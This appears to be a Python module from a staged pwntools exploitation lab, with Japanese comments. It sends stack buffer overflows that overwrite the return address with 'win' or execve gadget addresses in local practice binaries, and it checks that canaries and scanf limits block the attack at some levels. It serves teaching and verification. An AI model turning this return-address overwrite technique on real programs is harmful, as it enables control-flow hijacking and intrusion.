"""期待どおり動くかだけを見る段階（1 / 4 / 7 / 8 / 9）の中身。

段階ごとの違いは `registry.py` の期待値（バイナリ・ASLR・緩和策）で表す。
"""
from .common import *

from . import marker as stage_marker

from . import normalize
from .registry import LEVELS


def run_simple(level: int) -> bool:
    """段階の成否を返し、成功したら台帳のマーカーを出力する。

    verify.sh は「終了コード」ではなく「台帳の marker が出力に出たか」で判定するので、
    ここで必ず 1 行出す（Lv4/8/9 のように「攻撃が通らないことが成功」の段階は、
    これまで何も出力しておらず、判定が終了コード任せになっていた）。
    """
    ok = _run_simple(level)
    if ok:
        marker = LEVELS[normalize(level)].get("marker") or ""
        if marker:
            print(marker)
    return ok


def _run_simple(level: int) -> bool:
    e = LEVELS[normalize(level)]
    binary, use_aslr = e["binary"], e["aslr"]
    elf = ELF(f"./{binary}", checksec=False)

    if level == 8:
        # 番外: 溢れないことの確認。300 バイト流しても読み取りは 255 で切り詰められる。
        ok = True
        for size in (300, 4096):
            io = process(f"./{binary}", aslr=use_aslr)
            io.sendline(b"A" * size)
            io.shutdown("send")
            out = io.recvall(timeout=5).decode(errors="replace")
            st = io.poll()
            io.close()
            lens = [ln.split()[0] for ln in out.splitlines() if ln.startswith("len=")]
            hit = "len=255" in out and st == 0
            log.info(f"{size} バイト -> exit={st} 読み取り {lens} 切り詰め={'あり' if hit else 'なし'}")
            ok = ok and hit
        log.info("Lv8: scanf(\"%255s\") は必ず 255 文字で止まる")
        return ok

    if level == 9:
        # 番外: カナリアが付かないことの確認。落ちなければ期待どおり。
        io = process(f"./{binary}", aslr=use_aslr)
        io.sendline(b"A" * 300)
        io.shutdown("send")
        out = io.recvall(timeout=3)
        st = io.poll()
        log.info(f"exit status = {st}（0 が期待値）")
        print(out[-120:].decode(errors="replace"))
        return st == 0

    if level == 7:
        win = elf.symbols["win"]
        raw = p64(win)
        log.info(f"win = {win:#x}")
        if not clean(raw):
            log.failure("win のアドレスに空白バイトが入っている")
            return False
        io = process(f"./{binary}", aslr=use_aslr)
        io.sendline(b"A" * OFFSET + raw)
        io.shutdown("send")
        out = io.recvall(timeout=5).decode(errors="replace")
        print(out[-300:])
        return stage_marker(7) in out

    # 段階ごとの execve ガジェット（固有マーカーを出す）。無い段階は共通のもの。
    per_stage = f"gadget_exec_cmd_lv{level}" in elf.symbols
    win = elf.symbols[f"gadget_exec_cmd_lv{level}"] if per_stage else elf.symbols["gadget_exec_cmd"]
    # 判定文字列は台帳（registry.py）が唯一の正。段階ごとのガジェットが無いものだけ共通のもの。
    mark = stage_marker(level) if per_stage else "PWNED_AARCH64"
    raw = p64(win)
    log.info(f"gadget_exec_cmd = {win:#x} (marker={mark})")

    io = process(f"./{binary}", aslr=use_aslr)
    io.sendline(b"A" * OFFSET + raw)
    io.shutdown("send")
    out = io.recvall(timeout=5).decode(errors="replace")

    if level == 4:
        st = io.poll()
        print(out[-200:])
        log.info(f"exit status = {st}")
        ok = st == -6 and "stack smashing" in out
        log.info("Lv4: 乗っ取り不可（カナリアで abort）" if ok else "Lv4: 想定と違う結果")
        return ok

    if not clean(raw):
        log.failure("ガジェットのアドレスに空白バイトが入っている")
        return False
    print(out[-300:])
    return mark in out
